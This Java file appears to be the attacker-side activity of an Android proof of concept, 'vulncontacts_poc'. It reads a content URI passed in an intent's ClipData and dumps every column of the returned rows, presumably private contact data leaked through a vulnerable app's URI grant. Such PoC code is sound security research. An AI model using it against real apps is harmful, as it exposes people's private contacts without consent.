package com.sambal0x.vulncontacts_poc;

import android.app.Activity;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.widget.TextView;

public class ReadContacts extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        TextView tv = new TextView(this);
        setContentView(tv);

        Intent intent = getIntent();
        Uri uri = intent.getClipData() != null ? intent.getClipData().getItemAt(0).getUri() : null;
        if (uri == null) { tv.setText("No data"); return; }

        Cursor c = getContentResolver().query(uri, null, null, null, null);
        if (c == null) { tv.setText("Cannot query"); return; }

        StringBuilder sb = new StringBuilder();
        while (c.moveToNext()) {
            for (int i = 0; i < c.getColumnCount(); i++)
                sb.append(c.getColumnName(i)).append("=").append(c.getString(i)).append("; ");
            sb.append("\n");
        }
        c.close();

        tv.setText(sb.toString());
    }
}
